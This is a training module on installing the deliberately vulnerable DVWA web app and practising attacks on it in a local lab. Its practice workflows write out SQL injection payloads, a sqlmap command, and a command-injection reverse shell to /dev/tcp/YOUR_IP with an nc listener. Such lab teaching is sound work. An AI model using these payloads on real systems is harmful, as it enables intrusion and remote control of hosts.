# 02 · DVWA Setup

> **Module:** `06-tools-and-labs/02-dvwa-setup.md`
> **Series:** Tools & Labs → DVWA

---

## What Is DVWA?

**Damn Vulnerable Web Application (DVWA)** is a deliberately insecure PHP/MySQL web application designed for security professionals and students to practice common web vulnerabilities in a **safe, legal, and controlled environment**.

| Attribute | Detail |
|-----------|--------|
| **Language** | PHP |
| **Database** | MySQL / MariaDB |
| **Purpose** | Legal hands-on practice for web security testing |
| **License** | GNU GPLv3 (free and open source) |
| **Source** | [github.com/digininja/DVWA](https://github.com/digininja/DVWA) |

### Vulnerability Coverage

| Category | Description |
|----------|-------------|
| **Brute Force** | Password brute-forcing login forms |
| **Command Injection** | OS command injection (CWE-78) |
| **CSRF** | Cross-Site Request Forgery |
| **File Inclusion** | LFI (Local File Inclusion) and RFI |
| **File Upload** | Insecure file upload leading to RCE |
| **Insecure CAPTCHA** | Bypass logic flaws in CAPTCHA |
| **SQL Injection** | Manual and automated SQLi (CWE-89) |
| **SQL Injection (Blind)** | Time-based and boolean blind SQLi |
| **Weak Session IDs** | Predictable session token analysis |
| **XSS (Reflected)** | Client-side JavaScript injection |
| **XSS (Stored)** | Persistent XSS |
| **XSS (DOM)** | DOM-based XSS |

---

## Installation Options

### Option 1: Docker (Recommended — Fastest)

```bash
# Pull and run DVWA via Docker
docker pull ghcr.io/digininja/dvwa

docker run --rm -it -p 80:80 ghcr.io/digininja/dvwa

# Access at:
# http://localhost/
# Default login: admin / password
```

### Option 2: Docker Compose (Persistent)

```yaml
# docker-compose.yml
version: '2.3'

services:
  dvwa:
    image: ghcr.io/digininja/dvwa
    ports:
      - "80:80"
    environment:
      - DB_SERVER=db
    depends_on:
      db:
        condition: service_healthy

  db:
    image: mysql:8.0
    environment:
      - MYSQL_ROOT_PASSWORD=dvwa
      - MYSQL_DATABASE=dvwa
      - MYSQL_USER=dvwa
      - MYSQL_PASSWORD=p@ssw0rd
    healthcheck:
      test: ["CMD", "mysqladmin", "ping", "-h", "localhost"]
      interval: 5s
      timeout: 10s
      retries: 5
```

```bash
docker compose up -d
# Visit http://localhost
```

### Option 3: Local LAMP/WAMP Stack

```bash
# Clone repository
git clone https://github.com/digininja/DVWA.git /var/www/html/dvwa

# Copy config
cp /var/www/html/dvwa/config/config.inc.php.dist \
   /var/www/html/dvwa/config/config.inc.php

# Edit config — set DB credentials
nano /var/www/html/dvwa/config/config.inc.php

# Set permissions
chmod -R 777 /var/www/html/dvwa/hackable/uploads/
chmod -R 777 /var/www/html/dvwa/external/phpids/0.6/lib/IDS/tmp/

# Visit http://localhost/dvwa/setup.php → Click "Create / Reset Database"
```

### Option 4: TryHackMe / HackTheBox (Online — No Setup)

- [TryHackMe DVWA Room](https://tryhackme.com/room/dvwa) — Browser-based, no local setup needed

---

## First-Time Configuration

1. **Navigate to:** `http://localhost/setup.php`
2. Click **"Create / Reset Database"**
3. **Login:** `admin` / `password`
4. **Set Security Level:** `DVWA Security` tab → Select difficulty
   - `Low` — No security controls (raw vulnerable code)
   - `Medium` — Partial, bypassable defenses
   - `High` — Stronger defenses (still exploitable with technique)
   - `Impossible` — Fully hardened (shows what secure code looks like)

---

## Practice Workflow: SQL Injection on DVWA (Low)

```
1. Login to DVWA → Navigate to "SQL Injection"
2. Security Level: Low
3. In the User ID field, enter: 1
   → Observe: First name: admin / Surname: admin

4. Enter: ' (single quote)
   → Error: "You have an error in your SQL syntax..."
   → Confirmed: injectable!

5. Enter: 1' OR '1'='1
   → All users returned → Login bypass confirmed

6. Use Burp Suite to capture the request → Send to Repeater
7. Try UNION-based extraction:
   1' UNION SELECT null, database()--

8. Use sqlmap to automate:
   sqlmap -u "http://localhost/vulnerabilities/sqli/?id=1&Submit=Submit" \
          --cookie="PHPSESSID=YOUR_SESSION; security=low" \
          --dbs
```

---

## Practice Workflow: Command Injection on DVWA (Low)

```
1. Navigate to "Command Injection"
2. Enter a valid IP: 127.0.0.1
   → Observe PING output

3. Inject: 127.0.0.1; whoami
   → Response includes: www-data (or apache user)

4. Try reverse shell:
   127.0.0.1; bash -i >& /dev/tcp/YOUR_IP/4444 0>&1
   
   # On attacker machine (setup listener first):
   nc -lvnp 4444
```

---

## Pairing DVWA with Burp Suite

```
1. Set Burp Proxy: 127.0.0.1:8080
2. Configure browser to use Burp as proxy
3. Enable Intercept in Burp
4. Perform actions in DVWA
5. Capture and modify requests in Burp
6. Send modified requests to Repeater/Intruder for testing
```

---

## Legal & Ethical Notice

> ⚠️ **DVWA is intentionally vulnerable.** Only run it:
> - On a **local machine** or **isolated lab network**
> - **Never** expose it to the internet (even temporarily)
> - In a **VM or Docker container** (not your host OS directly)
> - Only for **educational and authorized testing** purposes

---

## 🔗 External References

1. [DVWA GitHub Repository](https://github.com/digininja/DVWA)
2. [TryHackMe – DVWA Room](https://tryhackme.com/room/dvwa)
3. [PortSwigger Web Security Academy (Free Labs)](https://portswigger.net/web-security)

---

*← [01 · Burp Suite](./01-burp-suite-intro.md) | Next Module: [Career & Industry →](../07-career-and-industry/01-roles-and-specializations.md)*

## Related Notes & Lab Applications
* [OWASP Top 10](../03-web-application-security/02-owasp-top-10.md)
* [SQL Injection](../03-web-application-security/03-sql-injection.md)
* [Command Injection](../03-web-application-security/04-command-injection.md)
* [Start Here](../START%20HERE.md)
